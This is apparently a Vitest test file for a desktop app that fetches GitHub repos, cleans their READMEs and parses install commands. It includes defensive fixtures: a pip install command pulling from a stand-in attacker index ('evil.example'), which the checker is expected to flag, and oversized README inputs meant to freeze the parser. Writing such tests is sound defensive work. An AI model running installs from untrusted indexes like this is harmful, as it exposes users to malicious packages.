import { afterEach, describe, expect, it, vi } from 'vitest'
import { cleanReadme, fetchRepo, findInstallCommands, parseRepoInput } from '../src/main/github'
import { parseInstall } from '../src/main/packageCheck'
import { matchRepo } from '../src/renderer/src/lib/repoMatch'
import type { RepoContext } from '../src/shared/types'

afterEach(() => vi.unstubAllGlobals())

describe('adding a GitHub repo', () => {
  it.each([
    ['https://github.com/nmap/nmap', 'nmap', 'nmap'],
    ['https://github.com/sherlock-project/sherlock.git', 'sherlock-project', 'sherlock'],
    ['git@github.com:owner/my.repo.git', 'owner', 'my.repo'],
    ['owner/repo', 'owner', 'repo']
  ])('understands %s', (input, owner, repo) => {
    expect(parseRepoInput(input)).toEqual({ owner, repo })
  })

  it('refuses anything that is not a GitHub repo', () => {
    expect(() => parseRepoInput('https://example.com/owner/repo')).toThrow(/GitHub repository/)
  })

  it('reads several different repos, each with its own details', async () => {
    const reply = (body: unknown, status = 200): Response => new Response(typeof body === 'string' ? body : JSON.stringify(body), { status })
    vi.stubGlobal('fetch', async (url: string) => {
      const name = /repos\/(\w+\/\w+)/.exec(url)?.[1]
      if (url.endsWith('/readme')) return reply(`# ${name}\n\nAbout ${name}.`)
      if (url.includes('/git/trees/')) return reply({ tree: [{ path: 'README.md', type: 'blob' }] })
      if (name) return reply({ full_name: name, html_url: `https://github.com/${name}`, description: null, language: 'Go', stargazers_count: 1, default_branch: 'main' })
      return reply('', 404)
    })
    const [a, b] = [await fetchRepo('one/alpha'), await fetchRepo('two/beta')]
    expect(a.context).toContain('About one/alpha.')
    expect(b.context).toContain('About two/beta.')
    expect(matchRepo('how do I use beta?', [a, b])?.fullName).toBe('two/beta')
  })

  it('picks the saved repo a message names', () => {
    const repo = (fullName: string): RepoContext => ({ fullName, url: '', description: '', language: null, stars: 0, defaultBranch: 'main', files: [], context: '', fetchedAt: 0 })
    const saved = [repo('sherlock-project/sherlock'), repo('projectdiscovery/subfinder')]
    expect(matchRepo('how does subfinder work?', saved)?.fullName).toBe('projectdiscovery/subfinder')
    expect(matchRepo('my wifi is slow', saved)).toBeNull()
  })
})

describe('README clean-up', () => {
  it('removes badges, images, comments, diagrams and HTML but keeps the text', () => {
    const md = [
      '<p align="center"><img src="logo.png"></p>',
      '[![CI](https://x/badge.svg)](https://x) [![npm](https://y/badge.svg)](https://y)',
      '# Tool',
      '<!-- hidden\nnote -->',
      '- [Install](#install)',
      '```mermaid',
      'graph TD',
      '```',
      'Finds open ports.   ',
      '```bash',
      'pip install tool',
      '```'
    ].join('\n')
    expect(cleanReadme(md)).toBe('# Tool\n\nFinds open ports.\n```bash\npip install tool\n```')
  })

  it('finds install commands in code blocks and inline code', () => {
    expect(findInstallCommands('Use `pipx install tool` or:\n```bash\n$ sudo apt install tool\necho hi\n```')).toEqual(['pipx install tool', 'sudo apt install tool'])
  })

  it('stays fast on a README made to freeze the app', () => {
    const start = performance.now()
    for (const piece of ['<!--', '<img ', '<a', '\n', ' ', '```\n', '```', '[![', '![a](', '- [', '`', '```dot\n', '&#1']) {
      const hostile = piece.repeat(Math.floor(300_000 / piece.length))
      findInstallCommands(cleanReadme(hostile))
      findInstallCommands(cleanReadme(`x${hostile}x`))
    }
    expect(performance.now() - start).toBeLessThan(5000)
  })
})

describe('install commands', () => {
  it('reads the package name and where it comes from', () => {
    expect(parseInstall('pip install "mitsu[all]>=1.2"')).toMatchObject({ registry: 'pypi', packages: ['mitsu'] })
    expect(parseInstall('npm install -g @scope/pkg@1.0')).toMatchObject({ registry: 'npm', packages: ['@scope/pkg'] })
  })
  it('does not trust a command that uses another source', () => {
    expect(parseInstall('pip install --index-url http://evil.example tool')?.unclear).toBeTruthy()
  })
})
